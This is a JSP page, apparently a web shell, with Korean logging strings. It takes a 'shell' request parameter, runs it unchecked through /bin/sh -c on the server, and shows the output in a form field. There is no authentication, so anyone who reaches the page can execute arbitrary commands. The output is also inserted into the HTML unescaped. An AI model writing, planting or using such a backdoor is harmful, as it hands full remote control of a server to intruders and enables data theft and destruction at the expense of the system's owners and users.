<%@ page language="java" contentType="text/html; charset=utf-8"%>
<%@ page import="java.io.*, 
java.util.*
"%>
<%!
    public static Object processExec(String[] command) {
        StringBuilder sb2 = new StringBuilder("command를 실행 합니다. command : ");
         for (int i = 0; i < command.length; i++) {
             sb2.append(command[i]).append(",");
         }
        System.out.println(sb2.toString());
        String lineStr = null;
        BufferedReader br = null;
        Process process = null;
        StringBuilder sb = new StringBuilder();
        InputStreamReader inputStreamReader = null;
        InputStream inputStream = null;

        Object result = null;

        try {
            process = new ProcessBuilder(command).start();

            inputStream = process.getInputStream();
            inputStreamReader = new InputStreamReader(inputStream);

            br = new BufferedReader(new InputStreamReader(
                    process.getInputStream()));

            process.waitFor();

            while ((lineStr = br.readLine()) != null) {
                sb.append(lineStr).append("\n");
            }

            result = sb.toString().trim();

        } catch (Exception e) {
            System.out.println("command 실행 도중 에러 발생 : " + e.getMessage());
        } finally {

            if (inputStream != null) {
                try {
                    inputStream.close();
                } catch (IOException e) {
                }
            }
            if (inputStreamReader != null) {
                try {
                    inputStreamReader.close();
                } catch (IOException e) {
                }
            }
            if (br != null) {
                try {
                    br.close();
                } catch (IOException e) {
                }
            }
            if (process != null) {
                try {
                    process.destroy();
                } catch (Exception e) {
                }
            }
        }

        return result;
    }

public interface CommandParser {

    public Object parse(String string);

}
%>


<%
	response.setHeader("Pragma", "No-cache");
	response.setHeader("Cache-Control", "no-cache");
	response.setHeader("Expires", "0");
%>
<%
	String shell = request.getParameter("shell");
        String result = null;
	if (shell != null && shell.trim().length() > 0){
		String[] command = {"/bin/sh","-c",shell};
        try {
            result = (String)processExec(command);
        } catch (Exception e) {
            System.out.println(e.getMessage());
        }
    }

 %>
 <html>
 
 
 
 	<form action="">
 		result<input type=input name=result value="<%=result%>" size=100 readonly><br>
 		cmd<input type=input name=shell value="" size=100>
 		<input type="submit" value="submit" />
 		
 	</form>
 </html>
